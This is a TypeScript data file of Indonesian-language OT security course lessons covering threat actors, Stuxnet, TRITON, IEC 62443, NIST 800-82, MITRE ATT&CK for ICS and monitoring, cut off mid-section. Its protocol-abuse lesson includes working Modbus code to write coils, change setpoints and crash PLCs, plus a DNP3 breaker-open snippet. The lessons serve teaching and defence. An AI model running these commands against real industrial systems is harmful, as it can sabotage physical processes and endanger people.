export const level4Content: Record<string, string> = {

"threat-actors": `## Threat Actors: Nation-State, Criminal, Insider

Memahami *siapa* yang menyerang OT dan *mengapa* adalah fundamental untuk threat modeling dan alokasi resource keamanan yang tepat.

### Kategori Threat Actor

**1. Nation-State / Advanced Persistent Threat (APT)**

Aktor paling berbahaya — didanai pemerintah, memiliki resource hampir tidak terbatas, dan target spesifik.

**Karakteristik:**
- **Motivasi**: sabotase, spionase industri, pengumpulan intelijen, posturing strategis
- **Kemampuan**: zero-day exploits, malware custom, operasi bertahun-tahun
- **Target**: infrastruktur kritis (grid listrik, pipeline, water), industri pertahanan
- **Contoh**: Sandworm (Rusia) — blackout Ukraina; Xenotime (Rusia) — TRITON; TEMP.Veles

**Tanda-tanda APT di OT:**
- Dwell time panjang (berbulan-bulan tanpa aksi) — tahap reconnaissance
- Living-off-the-land (menggunakan tools legitimate)
- Lateral movement yang sangat hati-hati dan lambat
- Target spesifik pada sistem keselamatan

---

**2. Cybercriminal / Ransomware Groups**

Motivasi finansial — semakin banyak menyasar OT karena **tekanan operasional memaksa korban bayar lebih cepat**.

**Karakteristik:**
- **Motivasi**: uang (ransom), data theft untuk dijual
- **Kemampuan**: bervariasi — dari script kiddie hingga sophisticated RaaS operators
- **Target**: perusahaan yang mampu bayar dan tidak bisa downtime lama
- **Contoh**: DarkSide (Colonial Pipeline), LockerGoga (Norsk Hydro), EKANS/SNAKE (Honda)

**Ransomware yang OT-aware:**
Generasi baru ransomware seperti **EKANS** secara eksplisit menghentikan OT processes:
\`\`\`
EKANS kill list (proses yang dihentikan):
- GE Proficy Historian
- Honeywell HMIWeb
- Inductive Automation Ignition
- OSIsoft PI System
- Siemens WinCC
\`\`\`

---

**3. Hacktivist**

Motivasi ideologis — menyerang perusahaan berdasarkan stance politik atau isu lingkungan.

**Karakteristik:**
- **Motivasi**: publisitas, pesan politik, "punish" perusahaan tertentu
- **Kemampuan**: umumnya rendah-menengah, tapi bisa hire APT capability
- **Target**: industri yang controversial (oil, mining, agrikultur)
- **Contoh**: Anonymous, GhostSec yang pernah klaim menyerang infrastruktur OT

---

**4. Insider Threat**

Orang dalam yang memiliki akses legitimate — paling sulit dideteksi.

**Tipe insider:**
| Tipe | Karakteristik |
|------|---------------|
| **Malicious** | Sengaja sabotase (mantan karyawan, suap) |
| **Negligent** | Tidak sengaja menyebabkan insiden (USB terinfeksi, klik phishing) |
| **Compromised** | Akunnya diambil alih oleh penyerang eksternal |

**Contoh nyata:**
- **Maroochy Water (2000)**: mantan kontraktor Australia sengaja melepas limbah sewage
- **Insider trading + sabotase**: kasus di industri energi di mana insider manipulasi data produksi

---

**5. Script Kiddie / Opportunistic**

Penyerang yang tidak target spesifik — memanfaatkan vulnerability yang tersedia di internet.

**Karakteristik:**
- Menggunakan tools yang sudah ada (Metasploit, Shodan)
- Target: perangkat OT yang **exposed ke internet** (terdaftar di Shodan)
- Kemampuan rendah, tapi bisa berbahaya karena tidak paham dampak OT

**Shodan OT Exposure:**
Ribuan device OT (PLC, HMI, SCADA) terindeks di Shodan karena salah konfigurasi. Ini target mudah untuk opportunistic attacker.

---

### Threat Intelligence untuk OT

Sumber threat intel khusus OT:
- **CISA ICS-CERT**: advisory gratis, paling lengkap
- **Dragos WorldView**: komersial, fokus ICS threat groups
- **Recorded Future**: komersial, dark web + geopolitical context
- **ISACs (Information Sharing & Analysis Centers)**: E-ISAC (energi), WaterISAC, ONG-ISAC`,

"stuxnet": `## Stuxnet: Full Anatomy

Stuxnet adalah titik balik dalam sejarah keamanan siber — pertama kalinya malware berhasil menyebabkan **kerusakan fisik nyata** pada peralatan industri. Memahami Stuxnet secara detail adalah wajib bagi setiap OT security practitioner.

### Konteks & Tujuan

- **Ditemukan**: Juni 2010 oleh Kaspersky Labs
- **Target**: Fasilitas pengayaan uranium Natanz, Iran
- **Tujuan**: Sabotase sentrifus IR-1 untuk memperlambat program nuklir Iran
- **Atribusi**: Diyakini kuat sebagai operasi bersama NSA Amerika + Unit 8200 Israel
- **Nama operasi**: "Operation Olympic Games" (dimulai masa Bush, dilanjutkan Obama)

---

### Empat Zero-Day Sekaligus

Ini yang membuat Stuxnet luar biasa — menggunakan **4 zero-day Windows** yang sebelumnya tidak diketahui publik:

| Zero-Day | CVE | Deskripsi |
|----------|-----|-----------|
| **LNK shortcut** | CVE-2010-2568 | Kode dieksekusi saat folder dilihat di Explorer |
| **Print Spooler** | CVE-2010-2729 | RCE via shared printer |
| **Task Scheduler** | CVE-2010-3338 | Privilege escalation |
| **Win32k.sys** | CVE-2010-2743 | Kernel privilege escalation |

Menggunakan 4 zero-day sekaligus sangat tidak biasa — menunjukkan resource yang sangat besar.

---

### Attack Chain Lengkap

**Phase 1: Initial Infection**
\`\`\`
USB drive terinfeksi
    ↓ (LNK zero-day: autorun saat dibuka di Explorer)
Windows workstation di fasilitas Natanz
    ↓ (air-gap, tidak ada koneksi internet)
\`\`\`

**Phase 2: Propagation**
\`\`\`
Workstation terinfeksi
    ↓ menyebar via:
    ├── USB drives (LNK exploit)
    ├── Network shares (Print Spooler exploit)
    ├── WMI (Win32k.sys exploit)
    └── Siemens Step 7 project files
\`\`\`

**Phase 3: Reconnaissance**
\`\`\`
Di setiap host yang terinfeksi, Stuxnet mencari:
    ├── Siemens Step 7 software?
    │       ↓ YA
    ├── Siemens S7-315-2 atau S7-417 PLC terhubung?
    │       ↓ YA
    ├── Profibus DP network dengan konfigurasi spesifik?
    │       ↓ YA
    └── Variable Frequency Drive (VFD) dari vendor Iran/Finlandia?
\`\`\`

**Phase 4: PLC Payload**
\`\`\`
Jika semua kondisi terpenuhi:
    1. Inject kode ke PLC S7-315/S7-417
    2. Intercept komunikasi Step 7 ↔ PLC (man-in-the-middle)
    3. Kirimkan data NORMAL ke monitoring system (deception)
    4. Sementara itu, manipulasi VFD frequency:
       - Normal: sentrifus spin ~1000 Hz
       - Stuxnet: sesekali spike ke 1400 Hz kemudian 2 Hz
       - Efek: metal fatigue, sentrifus rusak
\`\`\`

---

### Teknik Anti-Forensik

Stuxnet sangat canggih dalam menyembunyikan diri:
- **Rootkit**: menyembunyikan file dari Windows Explorer dan Task Manager
- **Signed drivers**: menggunakan certificate curian dari Realtek dan JMicron
- **Intercept Step 7 API**: menyembunyikan kode PLC yang diinjeksi dari engineer
- **Intercept SCADA data**: mengirim data normal ke HMI sementara proses rusak

---

### Dampak & Legacy

- ~1.000 sentrifus IR-1 rusak (setara ~20% total)
- Program nuklir Iran mundur diperkirakan 1-2 tahun
- Stuxnet kode bocor ke internet 2010 → menjadi blueprint malware OT selanjutnya

**Legacy Stuxnet untuk OT Security:**
1. Membuktikan **air-gap bisa ditembus** via USB
2. Membuktikan **malware bisa merusak infrastruktur fisik**
3. Lahirnya industri OT security sebagai bidang khusus
4. Semua malware ICS sesudahnya (Industroyer, TRITON, PIPEDREAM) terinspirasi Stuxnet

---

### Lesson Learned

✅ Air-gap TIDAK cukup jika media fisik (USB) masih digunakan
✅ Industrial protocols (Step 7, S7) butuh integritas verification
✅ Monitoring anomali pada peralatan fisik (frekuensi, getaran) bisa deteksi serangan
✅ Supply chain attack (certificate curian) adalah vektor yang valid
✅ Vendor workstation (Step 7 laptops) adalah attack surface kritis`,

"triton": `## TRITON/TRISIS: Serangan pada Safety System

TRITON adalah malware paling berbahaya yang pernah ditemukan — dirancang khusus untuk menonaktifkan **Safety Instrumented System (SIS)**, lapisan proteksi terakhir sebelum bencana fisik.

### Apa yang Membuat TRITON Unik

Semua malware ICS sebelumnya menyerang **control systems** (SCADA, DCS, PLC). TRITON berbeda — ini menyerang **safety systems** yang dirancang untuk mencegah bencana.

> Tujuannya bukan hanya menghentikan proses — tujuannya adalah **mencegah safety system merespons** saat proses berbahaya terjadi.

Ini ekuivalen dengan: menyabotase airbag dan seat belt sebelum menabrakkan mobil.

---

### Target: Schneider Electric Triconex SIS

Triconex adalah Safety Instrumented System (SIS) yang sangat populer di industri petrokimia dan oil & gas:
- **Triple Modular Redundancy (TMR)**: tiga prosesor independen, voting 2-of-3
- **Safety Integrity Level 3 (SIL 3)**: salah satu standar keselamatan tertinggi
- Didesain untuk **"fail-safe"** — jika ada masalah, otomatis shutdown proses

**Triconex memiliki firmware protection** — mode kunci fisik (key switch) yang seharusnya mencegah perubahan firmware dari jaringan.

---

### Attack Timeline

**2014–2017: Reconnaissance & Staging**
\`\`\`
2014: Initial compromise jaringan IT via spearphishing
2015: Lateral movement ke OT network
2016: Reconnaissance SIS network, pelajari Triconex
2017: Deploy TRITON pada Engineering Workstation SIS
\`\`\`

**Desember 2017: Eksekusi**
\`\`\`
1. TRITON menyuntik kode berbahaya ke Triconex controllers
2. Controller masuk ke SAFE state secara tidak terduga (bug di payload)
3. Plant otomatis shutdown (ini yang membuat insiden terdeteksi)
4. Investigasi menemukan TRITON
\`\`\`

**Note:** TRITON hampir berhasil. Jika payload tidak ada bug, SIS akan disabled dan penyerang bisa trigger bencana fisik kapan saja.

---

### Komponen Malware TRITON

**TRITON framework (nama Dragos: TRISIS) terdiri dari:**

1. **TRITON**: main attack framework (Python)
2. **imain.bin**: custom firmware untuk Triconex controller
3. **inject.bin**: shellcode untuk injeksi ke TRICON memory
4. **TS_cnames.pyc**: library untuk encode/decode Triconex protocol (TriStation)

**TriStation Protocol Reverse Engineering:**
TriStation adalah proprietary protocol Schneider untuk komunikasi ke Triconex. Attacker harus **reverse engineer** protokol ini — ini membutuhkan kemampuan teknis sangat tinggi.

\`\`\`python
# Pseudocode cara TRITON communicate dengan Triconex:
connection = TriStation.connect(target_ip)
connection.read_program()        # download program untuk analisis
connection.upload_modified()     # upload program yang dimodifikasi
connection.change_mode('PROGRAM') # ubah mode untuk allow modification
\`\`\`

---

### Atribusi

- Dragos mengidentifikasi sebagai **XENOTIME** activity group
- FireEye/Mandiant mengidentifikasi **TEMP.Veles**
- Diyakini kuat sebagai Russia (CNIIHM — Central Scientific Research Institute of Chemistry and Mechanics)

---

### Implikasi untuk SIS Security

**Sebelum TRITON**, banyak yang percaya SIS aman karena:
- Terpisah secara fisik dari DCS
- Menggunakan hardware proprietary
- Engineering workstation di-isolasi

**Setelah TRITON**, kita tahu:**
1. **Isolation tidak cukup** — attacker punya waktu untuk reconnaissance panjang
2. **EWS SIS adalah target kritis** — harus dilindungi seperti SIS itu sendiri
3. **SIS network monitoring diperlukan** — meski terbatas
4. **Physical key switch harus locked** saat tidak ada maintenance
5. **Vendor firmware update harus diverifikasi** integritasnya`,

"iec-62443": `## IEC 62443 Series: Struktur & Key Parts

IEC 62443 adalah standar internasional paling komprehensif untuk keamanan **Industrial Automation and Control Systems (IACS)**. Ini bukan satu dokumen, tapi **seri standar** yang mencakup seluruh lifecycle keamanan OT.

### Mengapa IEC 62443?

Sebelum IEC 62443, tidak ada standar OT security yang komprehensif dan vendor-neutral. Berbagai industri menggunakan standar sektoral yang berbeda-beda (NERC CIP untuk listrik, API 1164 untuk pipeline, dll.).

IEC 62443 menyediakan:
- **Common language** untuk seluruh stakeholder (owner, integrator, vendor, regulator)
- **Framework yang scalable** dari SL 1 hingga SL 4
- **Coverage lengkap**: policy, design, implementation, operasi, produk

---

### Struktur Seri IEC 62443

\`\`\`
IEC 62443 Series
├── Part 1: General (Overview & concepts)
│   ├── 1-1: Terminology and concepts
│   ├── 1-2: Master glossary
│   ├── 1-3: System security compliance metrics
│   └── 1-4: IACS security lifecycle and use-cases
│
├── Part 2: Policies & Procedures (untuk Asset Owner)
│   ├── 2-1: Security management system (Requirements)
│   ├── 2-2: IACS protection rating
│   ├── 2-3: Patch management
│   └── 2-4: Security requirements for service providers
│
├── Part 3: System (untuk System Integrator)
│   ├── 3-1: Security technologies for IACS
│   ├── 3-2: Security risk assessment and system design
│   └── 3-3: System security requirements and SL
│
└── Part 4: Component (untuk Product Supplier/Vendor)
    ├── 4-1: Secure product development lifecycle requirements
    └── 4-2: Technical security requirements for components
\`\`\`

---

### Foundational Requirements (FR) IEC 62443-3-3

Tujuh **Foundational Requirements** yang harus dipenuhi sistem IACS:

| FR | Nama | Contoh Control |
|----|------|----------------|
| **FR 1** | Identification & Authentication Control | MFA, certificate-based auth |
| **FR 2** | Use Control | Least privilege, role-based access |
| **FR 3** | System Integrity | Anti-malware, integrity checking |
| **FR 4** | Data Confidentiality | Enkripsi data at rest dan in transit |
| **FR 5** | Restricted Data Flow | Network segmentation, firewall |
| **FR 6** | Timely Response to Events | Log monitoring, incident response |
| **FR 7** | Resource Availability | Redundancy, backup, recovery |

Setiap FR memiliki **System Requirements (SR)** yang lebih spesifik, dan setiap SR memiliki **Requirement Enhancements (RE)** untuk level yang lebih tinggi.

---

### Zone & Conduit Model

IEC 62443 mengoperasionalisasi konsep keamanan via **Zone & Conduit**:

**Zone:**
- Pengelompokan aset dengan Security Level yang sama
- Setiap zone harus didefinisikan: boundary, assets, SL target

**Conduit:**
- Jalur komunikasi antara dua zone
- Setiap conduit harus memiliki kontrol sesuai SL terendah zone yang terhubung

**Zone Security Level Assessment:**
\`\`\`
SL-T (Target): level yang ingin dicapai (dari risk assessment)
SL-C (Capability): level yang bisa dicapai dengan teknologi yang ada
SL-A (Achieved): level yang benar-benar dicapai setelah implementasi

SL-A ≥ SL-T adalah tujuan
\`\`\`

---

### IEC 62443-4-1: Secure Development Lifecycle (SDL)

Bagian ini khusus untuk **vendor produk OT** — mendefinisikan bagaimana produk harus dikembangkan secara aman:

1. **Security management**: governance, policy, training
2. **Specification of security requirements**: requirements dari perspektif attacker
3. **Secure by design**: threat modeling, architecture review
4. **Secure implementation**: secure coding, static analysis
5. **Security verification**: penetration testing, fuzz testing
6. **Security update management**: patch process, disclosure policy
7. **Security incident response**: PSIRT process

**Implikasi untuk procurement:**
Ketika membeli produk OT, tanyakan apakah vendor memiliki **IEC 62443-4-1 certification**. Vendor yang certified memiliki SDL yang terverifikasi.

---

### Siapa yang Menggunakan IEC 62443?

- **Regulasi**: EU NIS2 Directive merujuk IEC 62443
- **Chemical sector**: NAMUR mengadopsi 62443 sebagai standar
- **Oil & Gas**: dipersyaratkan oleh banyak operator besar
- **Procurement**: banyak perusahaan mewajibkan compliance 62443 untuk vendor`,

"nist-800-82": `## NIST SP 800-82 Rev3 Walkthrough

NIST Special Publication 800-82 adalah panduan keamanan ICS (Industrial Control Systems) dari National Institute of Standards and Technology Amerika. Revision 3 (2023) adalah update besar yang memodernisasi panduan ini untuk era IIoT dan cloud.

### Mengapa NIST SP 800-82?

Berbeda dari IEC 62443 yang bersifat normative (apa yang HARUS dilakukan), SP 800-82 lebih bersifat **guidance** — memberikan penjelasan praktis tentang cara mengimplementasikan keamanan OT.

**Kelebihan SP 800-82:**
- Gratis dan tersedia publik
- Sangat detail dengan contoh nyata
- Aligned dengan NIST Cybersecurity Framework (CSF)
- Direferensikan banyak regulasi AS

---

### Struktur SP 800-82 Rev3

**Chapter 1-2: Introduction**
- Definisi ICS, komponen, dan karakteristik unik
- Perbedaan IT vs OT security

**Chapter 3: ICS Threats, Vulnerabilities, Incidents**
- Kategori ancaman
- Vulnerability types khusus OT
- Case studies insiden

**Chapter 4: Security Program Development**
- OT Security Program lifecycle
- Governance dan kebijakan
- Risk management process

**Chapter 5: Applying the CSF to ICS**
- Mapping NIST CSF functions ke OT context

**Chapter 6: ICS Security Architecture**
- Reference architecture (Purdue)
- Defense in depth
- Network segmentation

**Appendices**:
- Catalog of security controls (mapped ke NIST SP 800-53)
- Vendors dan produk

---

### NIST CSF Functions Applied to OT

NIST Cybersecurity Framework mendefinisikan 5 fungsi. Berikut aplikasinya di OT:

**IDENTIFY**
- Asset inventory semua OT device
- Risk assessment berbasis consequence
- OT-specific governance policy
- Supply chain risk management untuk vendor OT

**PROTECT**
- Network segmentation (Purdue model)
- Access control (MFA, least privilege)
- Patch management (dengan constraints OT)
- Application allowlisting
- Removable media control (USB policy)
- Security awareness training untuk operator

**DETECT**
- Passive network monitoring (Claroty, Nozomi)
- OT-specific IDS signatures
- Baselining normal behavior
- Log collection dan SIEM integration
- Anomali pada process data (historian analytics)

**RESPOND**
- OT-specific incident response plan
- Safety first principle
- Communication protocol (internal, regulator, vendor)
- Forensic evidence preservation
- Manual operation fallback

**RECOVER**
- Backup dan restore PLC program
- Business continuity untuk OT
- Recovery testing (tabletop, simulation)
- Post-incident review

---

### Key Differences dari SP 800-82 Rev2 ke Rev3

Rev3 (2023) menambahkan:
- **IIoT dan cloud integration** guidance
- **Zero Trust principles** untuk OT
- **Software Bill of Materials (SBOM)** untuk firmware
- **OT-specific threat landscape** update (PIPEDREAM, dll.)
- Updated mapping ke NIST CSF 2.0

---

### Menggunakan SP 800-82 untuk Gap Assessment

Langkah praktis:
\`\`\`
1. Download SP 800-82 Rev3 (gratis di nist.gov)
2. Gunakan Appendix D: Security Control Catalog
3. Per control, evaluasi:
   - Apakah control sudah ada?
   - Jika ada, apakah efektif?
   - Jika tidak ada, apa prioritas implementasi?
4. Prioritaskan berdasarkan: consequence × likelihood × ease of implementation
\`\`\``,

"mitre-ics": `## MITRE ATT&CK for ICS: Tactics & Techniques

MITRE ATT&CK for ICS adalah knowledge base taktik dan teknik serangan yang digunakan adversary terhadap Industrial Control Systems. Ini adalah alat paling praktis untuk threat modeling dan deteksi di OT.

### Apa itu MITRE ATT&CK?

ATT&CK (Adversarial Tactics, Techniques & Common Knowledge) adalah framework yang mendokumentasikan *bagaimana* attacker beroperasi — berdasarkan observasi insiden nyata.

**Tiga matrix ATT&CK:**
1. **Enterprise** (IT/Windows/Linux/Cloud)
2. **Mobile** (iOS/Android)
3. **ICS** — khusus sistem kontrol industri

---

### Struktur ATT&CK for ICS

**Tactics** (What — apa yang ingin dicapai attacker)
**Techniques** (How — bagaimana tactic dieksekusi)
**Sub-techniques** (Specific implementation)
**Mitigations** (Cara mencegah)
**Detection** (Cara mendeteksi)

---

### 12 Tactics ICS Matrix

| Tactic | ID | Deskripsi |
|--------|----|-----------|
| **Initial Access** | TA0108 | Cara masuk ke ICS network |
| **Execution** | TA0104 | Menjalankan kode berbahaya |
| **Persistence** | TA0110 | Mempertahankan akses |
| **Privilege Escalation** | TA0111 | Dapatkan privilege lebih tinggi |
| **Evasion** | TA0103 | Hindari deteksi |
| **Discovery** | TA0102 | Pelajari environment ICS |
| **Lateral Movement** | TA0109 | Bergerak ke sistem lain |
| **Collection** | TA0100 | Kumpulkan data |
| **C2 (Command & Control)** | TA0101 | Komunikasi dengan attacker |
| **Inhibit Response Function** | TA0107 | Disable safety & protection |
| **Impair Process Control** | TA0106 | Ganggu kontrol proses |
| **Impact** | TA0105 | Efek fisik pada proses |

---

### Techniques Kritis yang Harus Dipahami

**T0817: Drive-by Compromise**
Akses awal via website yang dikunjungi engineer OT.

**T0862: Supply Chain Compromise**
Malware disuntik ke update software vendor sebelum sampai ke target (SolarWinds pattern di OT).

**T0843: Program Download**
Upload program berbahaya ke PLC (Stuxnet menggunakan ini).

**T0855: Unauthorized Command Message**
Kirim perintah langsung ke field device tanpa melalui controller normal (INDUSTROYER menggunakan IEC 104 langsung).

**T0816: Device Restart/Shutdown**
Reboot controller untuk disrupt process.

**T0857: System Firmware**
Modifikasi firmware controller (TRITON menggunakan ini pada Triconex).

**T0800: Activate Firmware Update Mode**
Masuk ke mode update firmware untuk bypass proteksi.

**T0830: Man in the Middle**
Intercept komunikasi antara EWS dan PLC (Stuxnet menggunakan ini).

---

### Menggunakan ATT&CK for ICS

**1. Threat Modeling**
Peta teknik yang relevan dengan environment kamu:
- Teknik apa yang bisa digunakan di environment spesifik ini?
- Teknik mana yang paling likely berdasarkan threat actor profil?

**2. Detection Development**
Untuk setiap technique, ATT&CK memberikan data sources yang perlu dimonitor:
- T0843 Program Download → monitor koneksi Engineering Workstation ke PLC, terutama di luar maintenance window

**3. Adversary Emulation**
Purple team exercise berbasis ATT&CK ICS:
- Red team mensimulasikan teknik spesifik
- Blue team berlatih deteksi dan respons

**4. Gap Assessment**
\`\`\`
Untuk setiap technique yang relevan:
- Apakah kita bisa mendeteksinya? (coverage)
- Apakah kita bisa mencegahnya? (mitigation)
- Apa yang terjadi jika technique ini berhasil? (impact)
\`\`\`

---

### Mapping ke Insiden Nyata

| Insiden | Key Techniques |
|---------|----------------|
| Stuxnet | T0843, T0830, T0857 |
| Industroyer | T0855, T0816 |
| TRITON | T0857, T0800, T0828 |
| Colonial Pipeline | Enterprise techniques → OT Inhibit (T0816) |

Gunakan ATT&CK for ICS Navigator (attack.mitre.org) untuk visualisasi.`,

"protocol-abuse": `## Protocol Abuse: Modbus Injection, DNP3 Spoofing

Industrial protocols dirancang untuk reliabilitas dan interoperabilitas, bukan keamanan. Tidak ada autentikasi bawaan di Modbus atau DNP3 klasik — siapa pun yang bisa akses jaringan bisa kirim perintah yang valid.

### Modbus Attack Techniques

**1. Reconnaissance via Read**
\`\`\`python
from pymodbus.client import ModbusTcpClient

client = ModbusTcpClient('192.168.1.100', port=502)
client.connect()

# Scan holding registers untuk temukan data sensitif
for addr in range(0, 1000):
    result = client.read_holding_registers(addr, 1, slave=1)
    if not result.isError():
        print(f"Register {addr+40001}: {result.registers[0]}")
\`\`\`

Attacker bisa memetakan seluruh register space tanpa autentikasi.

**2. Coil Write Attack (Force Output)**
\`\`\`python
# FC 05: Force Single Coil — matikan pompa
client.write_coil(address=0, value=False, slave=1)

# FC 15: Write Multiple Coils — matikan semua pompa sekaligus
client.write_coils(address=0, values=[False]*16, slave=1)
\`\`\`

**3. Register Manipulation (Setpoint Attack)**
\`\`\`python
# FC 06: Tulis setpoint suhu berbahaya
# Register 40010 = Temperature Setpoint (normal: 80°C = value 800)
client.write_register(address=9, value=9999, slave=1)  # set ke 999.9°C!
\`\`\`

**4. PLC DoS via Exception**
Beberapa PLC tua masuk ke fault state jika menerima function code tidak valid:
\`\`\`python
# Kirim invalid function code berulang
import socket
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.connect(('192.168.1.100', 502))
# Crafted packet dengan FC tidak valid
sock.send(b'\\x00\\x01\\x00\\x00\\x00\\x06\\x01\\xAA\\x00\\x00\\x00\\x01')
\`\`\`

---

### DNP3 Attack Techniques

**1. Direct Operate Attack**
DNP3 memiliki mekanisme SELECT-OPERATE untuk kontrol, tapi juga DIRECT OPERATE yang lebih cepat dan kurang aman:

\`\`\`python
from dnp3_python.dnp3station.master import MyMaster

# DIRECT OPERATE: buka circuit breaker tanpa SELECT terlebih dahulu
master.send_direct_operate_command(
    OperationType.LATCH_OFF,
    group=12, variation=1,
    index=0  # Breaker #1
)
\`\`\`

**2. Replay Attack**
Karena DNP3 klasik tidak punya timestamp validation, attacker bisa capture dan replay perintah:
\`\`\`
1. Sniff: capture frame "OPEN BREAKER" yang dikirim master ke outstation
2. Replay: kirim frame yang sama kapan pun diinginkan
3. Effect: breaker terbuka di waktu yang tidak diharapkan
\`\`\`

**3. Man-in-the-Middle (DNP3 Session Hijack)**
\`\`\`
Attacker posisikan diri antara Master dan Outstation:
Master → [MITM] → Outstation

MITM bisa:
- Intercept semua measurements → manipulasi data yang dilihat operator
- Modify commands → ubah setpoint atau perintah operator
- Block commands → operator kehilangan kontrol
\`\`\`

---

### Detection: Anomali yang Harus Dimonitor

**Untuk Modbus:**
- Write commands dari host yang tidak diharapkan (bukan HMI/SCADA)
- Write ke register yang seharusnya read-only di operasi normal
- Function code yang tidak pernah digunakan (FC 8 = Diagnostics)
- Broadcast messages (slave address 0x00) — jarang digunakan secara legitimate
- Volume request yang tidak biasa tinggi

**Untuk DNP3:**
- Direct Operate tanpa SELECT dari sumber unexpected
- Unsolicited response dari outstation yang tidak dikonfigurasi
- Integrity poll di luar jadwal (bisa reconnaissance)
- DNP3 dari sumber IP yang tidak ada di whitelist

**Suricata Rule Example:**
\`\`\`
# Detect Modbus Write ke register apapun dari source selain HMI
alert tcp !$OT_HMI_IPS any -> $OT_PLC_IPS 502 (
    msg:"Unauthorized Modbus Write Command";
    content:"|00 00 00 00|";  # Protocol ID + Reserved
    offset:2; depth:4;
    byte_test:1,&,0x80,7;    # Function code >= 0x80 is response
    threshold:type limit, track by_src, count 1, seconds 60;
    sid:9000001; rev:1;
)
\`\`\`

---

### Mitigasi Protocol Abuse

1. **Network segmentation**: hanya HMI/SCADA yang boleh kirim command ke PLC
2. **Firewall OT-aware**: Tofino, Claroty, atau firewall dengan Modbus deep packet inspection
3. **Unidirectional communication** di area kritikal: data diode
4. **DNP3 Secure Authentication v5**: tambahkan HMAC ke DNP3 commands
5. **OPC UA** sebagai pengganti Modbus untuk sistem baru: sudah include security bawaan`,

"defense-in-depth": `## Defense in Depth Applied to OT

Defense in depth (DiD) adalah strategi keamanan berlapis — jika satu lapisan gagal, lapisan berikutnya masih ada. Di OT, DiD sangat penting karena tidak ada satu kontrol yang sempurna.

### Prinsip Defense in Depth

Terinspirasi dari strategi militer: hadapi musuh di setiap lapisan pertahanan, perlambat kemajuan, berikan waktu untuk respons.

Di OT, lapisan pertahanan mencakup:

**Lapisan 1: Kebijakan & Prosedur**
- OT Security Policy
- Acceptable Use Policy
- Change Management Process
- Vendor Management Policy
- Incident Response Plan

**Lapisan 2: Keamanan Fisik**
- Access control ke control room
- Kunci panel PLC/DCS
- CCTV di server room
- Visitor management
- Proteksi physical USB port

**Lapisan 3: Network Perimeter**
- Firewall antara IT dan OT (IDMZ)
- Intrusion Detection/Prevention System
- Network segmentation (zone & conduit)
- No direct internet connection untuk OT

**Lapisan 4: Network Interior**
- VLAN segregation per zone
- PLC network terpisah dari HMI network
- Router dengan ACL antar subnet
- Monitoring traffic antar zone

**Lapisan 5: Host / Endpoint**
- Application allowlisting (McAfee SOLIDCORE, Carbon Black)
- Hardening OS (disable unused services, close unused ports)
- Patch management (dengan testing)
- Local firewall

**Lapisan 6: Aplikasi**
- Autentikasi dan otorisasi SCADA
- Audit logging semua aksi
- Integritas PLC program
- Signed firmware update

**Lapisan 7: Data**
- Backup konfigurasi secara reguler
- Enkripsi backup
- Historian access control
- Data integrity monitoring

---

### OT-Specific Defense Controls

**Application Allowlisting**
Berbeda dari antivirus (blacklist known-bad), allowlisting hanya mengizinkan aplikasi yang sudah disetujui berjalan:
- Di EWS: hanya TIA Portal, Step 7 yang boleh berjalan
- Di HMI: hanya SCADA client yang boleh berjalan
- Sangat efektif tapi butuh effort awal untuk build whitelist

**Industrial Intrusion Detection**
IDS yang memahami protokol OT:
- Claroty, Nozomi Networks, Dragos
- Zeek dengan OT plugins
- Bisa detect: unauthorized Modbus write, DNP3 anomali, new device

**Unidirectional Security Gateway (Data Diode)**
Untuk zona paling kritikal — hardware yang **secara fisik** hanya bisa transmit satu arah:
\`\`\`
OT Historian ──[Data Diode]──→ IT Historian replica
(data keluar dari OT, tidak ada yang bisa masuk)
\`\`\`
Produk: Waterfall Security, Owl Cyber Defense, OPSWAT

---

### Cyber-Informed Engineering (CIE)

Pendekatan paling modern untuk DiD di OT: **rancang sistem fisik sehingga konsekuensi serangan siber dibatasi secara teknik (engineering), bukan hanya software control.**

Contoh:
- Safety valve mekanis (tidak bisa dikontrol software) sebagai ultimate protection
- Physical interlock yang tidak bisa di-bypass via software
- Manual override yang selalu tersedia untuk operator

Pendekatan ini mengatakan: "Sekalipun penyerang mengambil alih seluruh sistem kontrol, sistem fisik masih safe karena ada proteksi mekanis."`,

"passive-monitoring": `## Prinsip Passive Monitoring di OT

Passive network monitoring adalah fondasi deteksi ancaman di OT. Berbeda dari IT di mana active scanning dan EDR agents bisa di-deploy bebas, di OT kita harus sangat berhati-hati dalam memilih metode monitoring.

### Mengapa Passive adalah Default di OT

Seperti dibahas sebelumnya, active scanning bisa crash legacy OT device. Passive monitoring menghindari risiko ini dengan hanya *mendengarkan* traffic yang sudah ada — tidak menginject paket baru.

**Prinsip passive monitoring:**
\`\`\`
OT Network traffic (yang sudah ada) → Copy/Mirror → Sensor (analisis offline)
                                                        ↑
                                              Tidak ada traffic baru
                                              yang dikirim ke OT network
\`\`\`

---

### Metode Capture Passive

**1. SPAN Port (Switch Port ANalyzer / Port Mirroring)**
- Konfigurasi switch untuk duplikasi traffic ke dedicated monitoring port
- **Kelebihan**: tidak butuh hardware tambahan, mudah dikonfigurasi
- **Kekurangan**: bisa drop packets saat switch congested; monitoring port harus non-blocking

\`\`\`
Switch configuration (Cisco example):
monitor session 1 source interface Gi0/1 - 0/24 both
monitor session 1 destination interface Gi0/48
\`\`\`

**2. Network TAP (Test Access Point)**
- Hardware device yang diinstal **inline** di kabel jaringan
- Pasif secara hardware — bahkan jika TAP mati, traffic tetap mengalir (fail-open)
- Mengirim salinan exact ke monitoring port
- **Kelebihan**: tidak drop packets, lebih reliable dari SPAN
- **Kekurangan**: butuh hardware, harus di-inline (maintenance window untuk install)

\`\`\`
[PLC] ──────[TAP]────── [Switch]
               │
           [Copy out]
               │
          [Sensor/IDS]
\`\`\`

**3. Inline Active Monitoring**
- Sensor ditempatkan di inline (traffic melewati sensor)
- Bisa di-configure untuk drop malicious traffic (aktif)
- Risiko: jika sensor crash → network putus (harus ada bypass)
- Hanya untuk environment dengan toleransi risiko lebih tinggi

---

### Apa yang Dianalisis

Dari traffic yang di-capture, passive monitoring menganalisis:

**Layer 2-3 Analysis:**
- ARP table → IP-MAC mapping → asset inventory
- Broadcast/multicast patterns
- New devices (unknown MAC address)

**Protocol-specific Analysis:**
- Modbus FC decode → read vs write, register yang diakses
- EtherNet/IP connection tracking
- Profinet device discovery (LLDP, DCP)
- OPC UA browse requests

**Behavioral Analysis:**
- Baseline "normal" traffic pattern
- Alert ketika ada deviasi dari baseline
- New communication pair yang belum pernah ada
- Volume anomaly (flood, unusual rate)

---

### Deployment Strategy

**Placement prioritas TAP/SPAN:**
